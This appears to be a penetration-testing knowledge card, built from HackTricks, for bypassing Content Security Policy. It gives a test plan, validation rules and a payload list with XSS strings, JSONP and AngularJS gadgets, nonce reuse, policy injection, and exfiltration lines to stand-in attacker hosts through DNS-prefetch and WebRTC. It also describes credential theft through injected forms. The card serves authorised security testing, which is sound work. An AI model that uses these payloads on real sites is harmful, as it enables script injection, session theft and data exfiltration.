# Content Security Policy (CSP) Bypass

`pentesting-web/content-security-policy-csp-bypass/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-security-policy-csp-bypass/README.md)

> A CSP is only as strong as its weakest source; misconfigured or injectable policies (unsafe-inline/eval, wildcards, whitelisted CDN/JSONP/open-redirect endpoints, missing base-uri/object-src, file upload + 'self', policy injection, server quirks) let an attacker execute script or exfiltrate data despite the policy, turning a blocked XSS/HTML-injection into a working one.

## Fire when you see (fingerprints)
- Response header Content-Security-Policy or Content-Security-Policy-Report-Only present, or a <meta http-equiv='Content-Security-Policy'> tag in HTML
- script-src containing 'unsafe-inline' or 'unsafe-eval'
- Wildcards or broad schemes in script-src: *, https:, data:
- Whitelisted third-party domains known to host JSONP/exec/exfil gadgets: *.google.com, www.google.com, ajax.googleapis.com, cdnjs.cloudflare.com, *.cloudfront.net, *.amazonaws.com, *.azurewebsites.net, *.herokuapp.com, *.firebaseapp.com, *.facebook.com, *.jsdelivr.com, *.hotjar.com, www.youtube.com, accounts.google.com
- Missing object-src/default-src, or missing base-uri directive
- script-src 'self' combined with a user file-upload feature
- A request parameter reflected inside the CSP header value (policy injection candidate)
- strict-dynamic with a nonce + a trusted loader that imports URLs read from DOM attributes (e.g. link[rel=modulepreload][data-plugin-name])
- require-trusted-types-for 'script' present (Trusted Types) — check if Report-Only or has a permissive 'default' policy
- PHP backend (header() can be suppressed by warnings / buffer / max_input_vars quirks)
- form-action 'self' or absent on a login page with reflected HTML injection


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* read the CSP (enforced vs Report-Only) from response headers and `<meta>`; confirm BOTH (a) a weakness — `unsafe-inline`/`unsafe-eval`, wildcard/broad scheme (`*`,`https:`,`data:`), a whitelisted gadget host, missing `object-src`/`base-uri`/`default-src`, a param reflected inside the policy, or Report-Only/weak Trusted Types — AND (b) a reachable injection sink to leverage it · *expect:* a named weak directive + a named injection point · *→* pass: P1 · fail: weak CSP but NO injection sink = defense-in-depth nit, not a finding — do not report alone.
- [P0.2] controlled account; proxy on; parse the policy with csp-evaluator / cspvalidator (see Tools); baseline the blocked-injection request where your payload is currently neutered (console CSP-violation visible).

**P1 · Surface mapping**
- [P1.1] enumerate injection sinks (reflected params, stored fields, DOM sinks) that land markup/script into a CSP-protected response — one line each.
- [P1.2] inventory every CSP source: list each whitelisted host and cross-check against JSONBee / known-gadget lists; flag `*`,`https:`,`data:`, missing `object-src`/`base-uri`/`default-src`, and `form-action` self/absent on login pages.
- [P1.3] flag special shapes: param reflected inside the CSP header (policy injection), `strict-dynamic`+nonce with a DOM-attribute-driven trusted loader, `require-trusted-types-for 'script'` (Report-Only? permissive default policy?), file-upload + `script-src 'self'`, PHP backend (header()-suppression quirks).

**P2 · Detection probes**
- [P2.1] *trigger:* `unsafe-inline` in script-src · *do:* inject `"/><script>alert(1)</script>` (see Payloads) · *expect:* benign marker fires, CSP-violation gone from console · *→* pass: P3 · fail: next.
- [P2.2] *trigger:* whitelisted host serves JSONP/exec gadgets · *do:* load the JSONP callback (google `/complete/search?...&callback=alert`, or AngularJS from cdnjs + `{{$eval.constructor(...)}}`) per Payloads · *expect:* callback executes attacker JS · *→* pass: P3 · fail: next.
- [P2.3] *trigger:* `*`/`https:`/`data:` in script-src · *do:* `<script src=https://attacker/evil.js>` or a `data:` script (see Payloads) · *expect:* external/data script runs · *→* pass: P3 · fail: next.
- [P2.4] *trigger:* `object-src`/`base-uri` missing · *do:* `<base href=//attacker>` to hijack a relative nonce'd script, or `<object data=data:text/html;base64,...>` · *expect:* hijacked load / object HTML executes · *→* pass: P3 · fail: next.
- [P2.5] *trigger:* param reflected inside the CSP value · *do:* inject `;script-src-elem *` (Chrome) or `;_` policy-drop (Edge) per Payloads · *expect:* policy overwritten/dropped, inline now allowed · *→* pass: P3 · fail: next.
- [P2.6] *trigger:* whitelisted-origin open redirect, or path-scoped script-src · *do:* point script-src at an open redirect on the allowed origin, or `..%2f` RPO (see Bypasses/Payloads) · *expect:* script loads from attacker-controlled final URL (redirects ignore path, CSP2 4.2.2.3) · *→* pass: P3 · fail: next.

**P3 · Confirmation**
- [P3.1] *do:* deterministic confirm — baseline (payload blocked, console shows CSP violation) vs one-changed-variable (the bypass vector applied) · *expect:* script execution with a unique benign marker (`alert(document.domain)` / `console.log(<uniq>)`) ONLY in the bypass case, and the violation error disappears · *→* pass: P4. Floor: benign marker only.

**P4 · Exploitation ladder**
- [P4.1] *do:* confirmed script exec → read one non-sensitive same-origin value (`document.domain`, or a CSRF token from YOUR own session) · *expect:* value surfaced to your marker · floor: your own session/token only. · *→* pass: P4.2.
- [P4.2] *trigger:* need to exfil under the policy · *do:* if `connect-src` open, benign fetch to OAST; if locked, DNS-prefetch `<link rel=dns-prefetch href=//DATA.attacker>` / WebRTC STUN / img-pixel / meta-refresh (see Payloads) · *expect:* one OAST/DNS callback carrying a benign planted marker · floor: exfil a planted canary, not real PII; one callback proves the channel, stop. (Note: DNS-prefetch fails in headless bots.) · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] ride to ceiling: reflected/HTML injection → full XSS → session/token theft or ATO despite CSP — demonstrate on YOUR controlled account only (read your own session cookie/token), stop at proof. (Related: XSS, iframes-in-xss-and-csp.)
- [P5.2] concrete chains (name pivot condition each): file-upload+`self` → host `picture.png.js` then `<script src=/uploads/...>` (Related: file upload); SOME+`self`+WordPress `_jsonp` (Related: some-same-origin-method-execution); strict-dynamic loader hijack via `<link rel=modulepreload data-plugin-name=...>` (needs ACAO on the module); nonce-reuse copy of a live `[nonce]`; CSP-restricting-CSP to disable a sanitizer → prototype pollution / DOM clobbering (Related); missing `form-action` → credential-form exfil via Referer (Related: dangling-markup); PHP header()-suppression (>1000 params / max_input_vars) drops CSP entirely; unkeyed-cookie reflection feeding injected markup via cache deception (Related: cache-deception).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the enforced CSP header verbatim, baseline blocked-payload + console violation, the working bypass req/resp, before/after console (violation gone + marker fired), screenshot of `alert(document.domain)`, OAST log for any exfil, HAR. Run the 8-gate. Severity = the demonstrated XSS/exfil ceiling (bypass alone with no injection ≠ finding); verify current-browser viability — card Notes flag several vectors (object-src/default-src, data: `unsafe-eval`) as no-longer-working / internally contradictory.

**P7 · Write-back**
- record confirmed / refuted (e.g. "all whitelisted hosts gadget-free, no unsafe-inline, no injection sink → not exploitable") / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a headless browser loads the sink and a benign DOM marker EXECUTES under the enforced policy — a sentinel `window.__x` set / `console.log(<uniq>)` observed (not that the payload appears in HTML) — in the bypass case ONLY, while the baseline shows the payload blocked with a console CSP-violation. Deterministic: violation present at baseline, violation gone + marker fired with the bypass vector applied. A bypass with no injection sink is NOT a finding.
- **Success shapes:** per-context execution each confirms differently — `unsafe-inline` inline `<script>`; whitelisted-host JSONP / vulnerable-AngularJS gadget; `*`/`https:`/`data:` external or `data:` script; missing `base-uri` (`<base>` hijack of a relative nonced script) / missing `object-src` (`<object data=data:…>`); policy injection (`;script-src-elem *` Chrome, `;_` Edge drop); whitelisted-origin open-redirect / RPO `..%2f` (redirects ignore path); `strict-dynamic` trusted-loader hijack (`<link rel=modulepreload data-plugin-name>`, needs ACAO on the module); nonce reuse; weak Trusted Types (Report-Only / permissive `default` / pass-through policy); file-upload+`self`; PHP `header()`-suppression dropping the policy. Exfil-only under strict CSP → one OAST/DNS callback (DNS-prefetch, WebRTC STUN, img-pixel) carrying a planted marker. A vector dead in the current browser is not a negative for the others — re-verify viability (card Notes flag object-src/default-src and the `data:` `unsafe-eval` payload as no-longer-working).
- **Benign proof (floor):** a DOM marker (`window.__x` / `console.log`), NEVER `alert/confirm/prompt` (freezes automation); read one non-sensitive same-origin value or your OWN session token; one OAST callback carrying a planted canary (not real PII), then stop.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — injection reaching script execution in another controlled user's context (→ session/token theft); Critical only if exec lands as a privileged principal / full ATO. Medium when interaction-required or exfil-only; the bypass vector alone (no exec) is not a severity.
- **Fallback:** clean deterministic oracle (benign DOM marker executes under the enforced policy; baseline violation disappears).

**Dedup:** mixed — per-input for each demonstrated XSS/exfil (injection sink × executing bypass vector = its own fix); the underlying weak-policy root cause (a whitelisted gadget host / `unsafe-inline` / missing directive / policy-injection point) collapses-by-root-cause to one policy-hardening finding + count · key = per XSS: host + injection-sink route-template + bypass directive; per policy: the weak directive/source (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Read the CSP from response headers (enforced vs Report-Only) and from meta tags; parse directives with csp-evaluator.withgoogle.com or cspvalidator.org
- Flag 'unsafe-inline'/'unsafe-eval', wildcards, and every whitelisted host — cross-check each host against JSONBee / known gadget lists
- Test whether a reflected parameter lands inside the policy declaration (policy injection); for Trusted Types, console-probe trustedTypes.defaultPolicy and trustedTypes.getPropertyType('div','innerHTML')
- For redirect bypass: look for open redirects on any allowlisted origin/path
- For base-uri: confirm page loads a script via relative path under a nonce (abuse <base>)
- Check for securitypolicyviolation event leakage and iframe csp attribute override possibilities


## Exploitation
- 'unsafe-inline': inject "/><script>alert(1);</script>
- 'unsafe-eval' / third-party CDN: load vulnerable AngularJS from cdnjs and run {{$eval.constructor('alert(1)')()}} or ng-csp class-name/ng-focus orderBy sandbox-escape gadgets; recaptcha main.min.js ng-controller gadget
- Wildcard/https:/data: script-src: <script src=https://attacker/evil.js> or <script src=data:text/javascript,alert(1337)>
- Missing object-src: <object data="data:text/html;base64,..."> or Flash charts.swf allowScriptAccess gadget
- File upload + 'self': upload picture.png.js (or a MIME-misinterpreted/polyglot file) then <script src=/uploads/picture.png.js>
- JSONP on whitelisted host: <script src=https://www.google.com/complete/search?client=chrome&q=x&callback=alert#1> or youtube/oembed/accounts.google.com revoke callback gadgets (JSONBee repo)
- Trusted third-party abuse: register on an allowlisted service (Facebook pixel fbq init/trackCustom, CloudFront/S3/Azure/Heroku/Firebase) to exec or exfiltrate
- base-uri missing: <base href=https://attacker.com/> hijacks a relative nonce'd script; also dangling-markup injection
- strict-dynamic trusted-loader hijack: inject <link rel=modulepreload data-plugin-name=probe href=//attacker/probe.js> so trusted bootstrap import()s attacker module (Discourse case; needs ACAO on module)
- nonce reuse: doc.defaultView.top.document.querySelector('[nonce]') to copy a live nonce onto an injected script
- form-action credential theft under strict CSP: inject GET login form, password manager autofills, submit to 'self' then <meta name=referrer content=unsafe-url>+<meta http-equiv=Refresh url=attacker> leaks creds in Referer; invisible full-page submit button for any-click
- Service Worker importScripts() is not limited by CSP


## Escalation
- Reflected/HTML injection -> script execution -> full XSS -> cookie/token theft or ATO despite CSP
- Data exfiltration under strict CSP with no external connect: location change, meta refresh, DNS prefetch (<link rel=dns-prefetch href=//DATA.attacker>), WebRTC ICE/STUN DNS leak (bypasses connect-src), CredentialsContainer FederatedCredential iconURL DNS, img-src * pixel exfil, Content-Security-Policy-Report-Only CRLF to leak script body
- CSP/iframe secret-URL leak: securitypolicyviolation blockedURI reveals redirect target; binary-search subdomain via toggling allowed img-src hosts
- Policy injection (Chrome): inject ;script-src-elem * / script-src-attr * to overwrite script-src and allow unsafe-inline; (Edge): inject ;_ to drop the entire policy
- CSP-restricting-CSP: tighten an allowed iframe's CSP (csp attribute or meta) to disable an anti-CSTI/sanitizer script, then exploit via prototype pollution/DOM clobbering
- Weak Trusted Types: Report-Only, or permissive 'default' policy returning input unchanged, or pass-through named policy / trusted-types * / 'allow-duplicates' -> reach DOM XSS sink


## Bypasses
- RPO (Relative Path Overwrite): <script src=https://example.com/scripts/react/..%2fangular%2fangular.js> — browser decodes %2f so server-path rules are bypassed
- Server-side redirect: whitelisted-path script-src bypassed because redirects ignore path (CSP2 4.2.2.3) — point to an open redirect on the allowed origin
- www.google.com/amp/s/example.com open redirect; any trusted endpoint with an open redirect becomes trusted-source bypass
- Bookmarklets (social-engineered drag/drop) execute in page context, bypassing CSP
- CVE-2020-6519: Chrome CSP bypass via javascript: iframe injecting a script element
- PHP header() suppression: >1000 GET params, response-buffer overload with warnings, or exceeding max_input_vars -> 'headers already sent' drops the CSP header
- SOME + 'self' + WordPress: /wp-json/wp/v2/users/1?_jsonp=... reflected JSONP enables Same-Origin-Method-Execution to run privileged same-origin endpoints
- Rewrite error page (open a long/error URL then rewrite its no-CSP body)


## Payloads
```
"/><script>alert(1);</script>  (unsafe-inline)
<script src=data:;base64,YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ==></script>  (unsafe-eval)
"><script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.js></script><div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>
"><script src="https://www.google.com/complete/search?client=chrome&q=hello&callback=alert#1"></script>  (JSONP)
<script src=https://example.com/scripts/react/..%2fangular%2fangular.js></script>  (RPO)
<base href="https://www.attacker.com/"/>  (missing base-uri)
<img src=x ng-on-error='doc=$event.target.ownerDocument;a=doc.defaultView.top.document.querySelector("[nonce]");b=doc.createElement("script");b.src="//example.com/evil.js";b.nonce=a.nonce;doc.body.appendChild(b)'/>  (nonce reuse)
?x=%3Bscript-src-elem+*&y=<script src=...>  (Chrome policy injection) ; ?x=;_  (Edge policy drop)
<link rel=dns-prefetch href=//SECRET.attacker.ch>  (DNS exfil)
new RTCPeerConnection({iceServers:[{urls:'stun:LEAK.dnsbin'}]})  (WebRTC exfil)
<link rel=modulepreload data-plugin-name=probe href=https://attacker.example/probe.js>  (strict-dynamic loader hijack)
<script src="/uploads/picture.png.js"></script>  (file upload + self)
```


## Tools
- csp-evaluator.withgoogle.com
- cspvalidator.org
- JSONBee (github.com/zigoo0/JSONBee) ready JSONP CSP-bypass endpoints
- csper.io (auto-generate a candidate CSP)
- polyglot-database (github.com/Polydet/polyglot-database) for upload polyglots


## Notes
- 'unsafe-eval' data: script note in the page is flagged by HackTricks as 'not working' (issue #653); the unsafe-eval payload shown is the working alternative.
- 'Lack of object-src and default-src' and some older vectors are marked 'no longer working' — verify current browser behavior before relying on them.
- Trusted Types only covers DOM XSS sinks; server-reflected/stored markup still needs script-src — so Trusted Types is not a substitute for a strong script-src.
- form-action is NOT covered by default-src; a missing form-action still allows credential-form exfil tricks.
- DNS-prefetch exfil reportedly does not work in headless browsers (bots).
- The real fix for the credential-theft form trick is fixing the HTML injection; CSP tightening is only defense-in-depth.


## Related
- pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md
- pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md
- pentesting-web/xss-cross-site-scripting/abusing-service-workers.md
- pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution.md
- pentesting-web/dangling-markup-html-scriptless-injection
- pentesting-web/cache-deception (unkeyed-cookie reflection feeding injected markup)
- Trusted Types / DOM XSS
- prototype pollution & DOM clobbering



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Cross-site TIMING oracle under img-src * (iframe time attack): raw shows a full blind-SQLi extraction primitive that measures page load time via performance.now()/iframe onload to exfiltrate a secret char-by-char when page CONTENT cannot be read and connect-src is blocked. Card collapses all img-src * cases into 'pixel exfil' and omits the timing-oracle variant entirely. Card should add: when you cannot read response content, use load-time timing (sleep-based SQLi + iframe onload diff) as a blind exfil channel.
- JS-in-image execution via 'unsafe-inline' + img-src *: raw describes embedding JS inside an image (e.g. upload crafted PNG to an allowed image host like Twitter), then using unsafe-inline XSS to load the image, extract and eval the embedded JS (secjuice technique). Card only lists polyglots under 'file upload + self' for loading a .js; it does not capture the distinct unsafe-inline+img-src* 'hide JS in a whitelisted-host image and re-execute' bypass.

**Accuracy / corrections:**
- Card payload line '<script src=data:;base64,...></script> (unsafe-eval)' mislabels the vector — in the raw this payload sits under the 'unsafe-eval' heading but raw flags that whole data: approach as 'not working' (issue #653). The card's own Notes correctly say the data: note is flagged not-working, but the Payloads block still presents it as the working unsafe-eval payload, which is internally contradictory.
